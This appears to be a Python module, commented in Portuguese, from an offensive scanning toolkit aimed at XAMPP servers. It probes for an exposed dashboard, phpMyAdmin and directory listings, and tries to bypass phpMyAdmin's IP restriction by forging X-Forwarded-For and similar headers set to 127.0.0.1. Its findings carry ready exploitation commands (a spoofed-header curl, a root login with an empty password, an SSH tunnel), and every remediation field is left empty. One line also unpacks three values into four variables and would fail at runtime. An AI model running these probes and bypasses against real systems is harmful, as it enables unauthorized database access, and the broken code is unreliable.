"""M20 — XAMPP, phpMyAdmin e bypass de restrição por IP."""

import re

from lib import common, config

META = {"id": "M20"}

CAMINHOS = ["/xampp/", "/dashboard/", "/phpmyadmin/", "/security/", "/applications.html",
            "/img/", "/phpinfo.php", "/server-status", "/webalizer/"]
BYPASS = ("X-Forwarded-For", "X-Real-IP", "Client-IP", "X-Client-IP")


def run(ctx):
    out, f = [], []
    dash, apps, pma, listagem = [], [], {}

    for porta in config.XAMPP_PORTS:
        if not common.tcp_open(ctx.target, porta):
            out.append(f"porta {porta} fechada")
            continue
        for c in CAMINHOS:
            r = common.http(ctx.xampp(c, porta), host_header=None, follow=False)
            out.append(f"{porta} {r['status']:3} {len(r['body']):6}B {c}")

            if c == "/dashboard/" and r["status"] == 200:
                dash.append(str(porta))
            elif c == "/img/" and r["status"] == 200:
                listagem.append(str(porta))
            elif c == "/applications.html" and r["status"] == 200:
                apps.append(str(porta))
            elif c == "/phpmyadmin/":
                if r["status"] == 200:
                    pma[porta] = "aberto"
                elif r["status"] == 403:
                    ok = []
                    for h in BYPASS:
                        rb = common.http(ctx.xampp(c, porta),
                                         extra_headers={h: "127.0.0.1"}, follow=False)
                        out.append(f"  bypass {h}: {rb['status']}")
                        if rb["status"] == 200:
                            ok.append(h)
                    pma[porta] = ok or "bloqueado"

    if listagem:
        f.append(common.achado(
            "baixo", f"Listagem de directório em /img/ ({', '.join(listagem)})",
            "200 com índice de ficheiros", "Inventário de imagens e nomes internos",
            explorar=[f"curl -s http://{ctx.target}:{listagem[0]}/img/"],
            corrigir=""))
        
    if dash:
        f.append(common.achado(
            "medio", f"Dashboard XAMPP acessível ({', '.join(dash)})",
            "200 em /dashboard/ — stack e estado dos serviços expostos",
            "Ponto de partida: revela phpMyAdmin, phpinfo e o htdocs.",
            explorar=[f"curl -s http://{ctx.target}:{p}/dashboard/" for p in dash],
            corrigir=""))

    for porta, estado in pma.items():
        if estado == "aberto":
            f.append(common.achado(
                "alto", f"phpMyAdmin aberto na porta {porta}",
                "formulário de login acessível",
                "Interface web à BD; com root sem password é dump total pelo browser.",
                explorar=[f"firefox http://{ctx.target}:{porta}/phpmyadmin/  # root / vazio"],
                corrigir=""))
        elif isinstance(estado, list):
            f.append(common.achado(
                "alto", f"phpMyAdmin bloqueado mas contornável na porta {porta}",
                "bypass por " + ", ".join(estado) + " devolve 200",
                "A restrição é por IP de origem e cede a cabeçalho forjado.",
                explorar=[f"curl -s -H '{estado[0]}: 127.0.0.1' "
                          f"http://{ctx.target}:{porta}/phpmyadmin/"],
                corrigir=""))
        else:
            f.append(common.achado(
                "medio", f"phpMyAdmin existe mas barrado (403) na porta {porta}",
                "403 Forbidden; cabeçalhos de bypass também 403",
                "Barreira apenas por IP: cede com túnel SSH ou shell no host.",
                explorar=[f"ssh -L 8080:127.0.0.1:{porta} utilizador@{ctx.target}  # se a 22 estiver aberta",
                          "# alternativa já provada: mysql -h ... -u root (M19)"],
                corrigir=""))

    if apps:
        f.append(common.achado(
            "baixo", f"Lista de aplicações XAMPP exposta ({', '.join(apps)})",
            "/applications.html -> 200", "Inventário das ferramentas instaladas",
            explorar=[f"curl -s http://{ctx.target}:{apps[0]}/applications.html"],
            corrigir=""))
    return common.resultado("\n".join(out), f)